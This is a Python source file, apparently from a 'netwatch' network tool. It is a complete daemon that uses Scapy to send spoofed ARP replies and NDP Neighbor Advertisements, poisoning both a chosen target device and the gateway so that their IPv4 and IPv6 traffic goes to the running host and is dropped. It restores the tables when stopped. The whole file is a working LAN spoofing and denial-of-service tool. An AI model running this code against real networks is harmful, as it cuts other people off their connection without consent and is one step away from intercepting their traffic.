"""
ARP + NDP spoofing daemon — blocks both IPv4 and IPv6 traffic.

Invoked as a detached subprocess by blocker.py. Runs indefinitely until
killed (or for `duration` seconds if set).

IPv4 blocking: ARP reply spoofing (Ether/ARP, Layer 2 sendp)
IPv6 blocking: NDP Neighbor Advertisement spoofing (ICMPv6 NA, Layer 2)

Both directions are poisoned:
  target  → told gateway MAC is OUR MAC  (target sends traffic to us, we drop it)
  gateway → told target  MAC is OUR MAC  (gateway sends traffic to us, we drop it)
"""
import argparse
import json
import os
import signal
import sys
import time
import traceback


def _get_scapy():
    from scapy.all import (
        ARP, Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr,
        sendp, get_if_hwaddr, conf,
    )
    return ARP, Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, sendp, get_if_hwaddr, conf


# ── IPv4 helpers ─────────────────────────────────────────────────────────────

def _arp_spoof(ARP, Ether, sendp, target_ip, target_mac, spoof_ip, our_mac, iface):
    pkt = Ether(dst=target_mac, src=our_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, hwsrc=our_mac,
    )
    sendp(pkt, iface=iface, verbose=False)


def _arp_restore(ARP, Ether, sendp, target_ip, target_mac, real_ip, real_mac, our_mac, iface):
    pkt = Ether(dst=target_mac, src=real_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=real_ip, hwsrc=real_mac,
    )
    for _ in range(5):
        sendp(pkt, iface=iface, verbose=False)
        time.sleep(0.1)


# ── IPv6 helpers ──────────────────────────────────────────────────────────────

def _ndp_spoof(IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, Ether, sendp,
               target_ipv6, target_mac, spoof_ipv6, our_mac, iface):
    """Send a spoofed NDP Neighbor Advertisement telling target_ipv6 that
    spoof_ipv6 is at our_mac (so target sends IPv6 traffic to us)."""
    if not target_ipv6 or not spoof_ipv6:
        return
    try:
        pkt = (
            Ether(dst=target_mac, src=our_mac) /
            IPv6(src=spoof_ipv6, dst=target_ipv6) /
            ICMPv6ND_NA(tgt=spoof_ipv6, R=0, S=1, O=1) /
            ICMPv6NDOptDstLLAddr(lladdr=our_mac)
        )
        sendp(pkt, iface=iface, verbose=False)
    except Exception:
        pass


def _ndp_restore(IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, Ether, sendp,
                 target_ipv6, target_mac, real_ipv6, real_mac, our_mac, iface):
    if not target_ipv6 or not real_ipv6:
        return
    try:
        pkt = (
            Ether(dst=target_mac, src=real_mac) /
            IPv6(src=real_ipv6, dst=target_ipv6) /
            ICMPv6ND_NA(tgt=real_ipv6, R=0, S=1, O=1) /
            ICMPv6NDOptDstLLAddr(lladdr=real_mac)
        )
        for _ in range(5):
            sendp(pkt, iface=iface, verbose=False)
            time.sleep(0.1)
    except Exception:
        pass


# ── Main loop ─────────────────────────────────────────────────────────────────

def run(target_ip, target_mac, gateway_ip, gateway_mac,
        iface, interval, duration, log_file):

    ARP, Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, sendp, get_if_hwaddr, conf = _get_scapy()

    active_iface = iface or conf.iface
    our_mac = get_if_hwaddr(active_iface)

    # ── Resolve IPv6 addresses ───────────────────────────────────────────────
    # Import here to avoid circular imports in the daemon subprocess
    sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    try:
        from netwatch import utils as _utils
        ipv6_neighbors = _utils.get_ipv6_neighbors()
        target_ipv6  = ipv6_neighbors.get(target_mac.lower())
        gateway_ipv6 = ipv6_neighbors.get(gateway_mac.lower())
        # Fallback: derive EUI-64 link-local from MAC
        if not target_ipv6:
            target_ipv6  = _utils.mac_to_link_local(target_mac) or None
        if not gateway_ipv6:
            gateway_ipv6 = _utils.mac_to_link_local(gateway_mac) or None
    except Exception as e:
        target_ipv6  = None
        gateway_ipv6 = None

    with open(log_file, "a") as f:
        f.write(f"[{time.time():.1f}] iface={active_iface} our_mac={our_mac}\n")
        f.write(f"[{time.time():.1f}] IPv4 target={target_ip}({target_mac})  gateway={gateway_ip}({gateway_mac})\n")
        f.write(f"[{time.time():.1f}] IPv6 target={target_ipv6}  gateway={gateway_ipv6}\n")
        if not target_ipv6:
            f.write(f"[{time.time():.1f}] WARNING: target IPv6 not found — only IPv4 will be blocked\n")

    start = time.time()
    cycle = 0
    _stop = False

    def _handle_stop(_signum, _frame):
        nonlocal _stop
        _stop = True

    for sig_name in ("SIGTERM", "SIGINT", "SIGBREAK"):
        sig = getattr(signal, sig_name, None)
        if sig is not None:
            try:
                signal.signal(sig, _handle_stop)
            except Exception:
                pass

    try:
        while not _stop:
            # ── IPv4 ──
            _arp_spoof(ARP, Ether, sendp, target_ip,  target_mac,  gateway_ip, our_mac, active_iface)
            _arp_spoof(ARP, Ether, sendp, gateway_ip, gateway_mac, target_ip,  our_mac, active_iface)

            # ── IPv6 ──
            if target_ipv6 and gateway_ipv6:
                _ndp_spoof(IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, Ether, sendp,
                           target_ipv6, target_mac, gateway_ipv6, our_mac, active_iface)
                _ndp_spoof(IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, Ether, sendp,
                           gateway_ipv6, gateway_mac, target_ipv6, our_mac, active_iface)

            cycle += 1
            if cycle % 10 == 0:
                with open(log_file, "a") as f:
                    f.write(f"[{time.time():.1f}] Cycle #{cycle} OK (ipv6={'yes' if target_ipv6 else 'no'})\n")

            if duration and (time.time() - start) >= duration:
                break
            time.sleep(interval)

    finally:
        with open(log_file, "a") as f:
            f.write(f"[{time.time():.1f}] Stopping — restoring ARP/NDP tables...\n")
        # Restore IPv4
        _arp_restore(ARP, Ether, sendp, target_ip, target_mac, gateway_ip, gateway_mac, our_mac, active_iface)
        _arp_restore(ARP, Ether, sendp, gateway_ip, gateway_mac, target_ip, target_mac, our_mac, active_iface)
        # Restore IPv6
        if target_ipv6 and gateway_ipv6:
            _ndp_restore(IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, Ether, sendp,
                         target_ipv6, target_mac, gateway_ipv6, gateway_mac, our_mac, active_iface)
            _ndp_restore(IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, Ether, sendp,
                         gateway_ipv6, gateway_mac, target_ipv6, target_mac, our_mac, active_iface)
        with open(log_file, "a") as f:
            f.write(f"[{time.time():.1f}] Tables restored.\n")
        # Clean up our state JSON if it still belongs to this worker PID
        try:
            pid_path = os.path.join(
                os.path.expanduser("~/.netwatch_blocks"),
                target_mac.lower().replace(":", "").replace("-", "") + ".json",
            )
            if os.path.exists(pid_path):
                with open(pid_path) as pf:
                    st = json.load(pf)
                if st.get("pid") == os.getpid():
                    os.remove(pid_path)
        except Exception:
            pass


# ── Entry point ───────────────────────────────────────────────────────────────

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target-ip",   required=True)
    p.add_argument("--target-mac",  required=True)
    p.add_argument("--gateway-ip",  required=True)
    p.add_argument("--gateway-mac", required=True)
    p.add_argument("--interval",    type=float, default=1.0)
    p.add_argument("--duration",    type=float, default=0.0)
    p.add_argument("--iface",       type=str,   default=None)
    args = p.parse_args()

    log_dir  = os.path.expanduser("~/.netwatch_blocks")
    os.makedirs(log_dir, exist_ok=True)
    log_file = os.path.join(log_dir, f"{args.target_mac.replace(':', '')}_daemon.log")

    with open(log_file, "a") as f:
        f.write(f"\n{'='*60}\n")
        f.write(f"[{time.time():.1f}] === NEW BLOCK SESSION (ARP+NDP) ===\n")
        f.write(f"[{time.time():.1f}] Args: {vars(args)}\n")

    try:
        run(
            args.target_ip, args.target_mac,
            args.gateway_ip, args.gateway_mac,
            args.iface,
            args.interval,
            args.duration if args.duration > 0 else None,
            log_file,
        )
    except Exception as e:
        with open(log_file, "a") as f:
            f.write(f"[{time.time():.1f}] FATAL ERROR: {e}\n")
            f.write(traceback.format_exc())
        sys.exit(1)


if __name__ == "__main__":
    main()
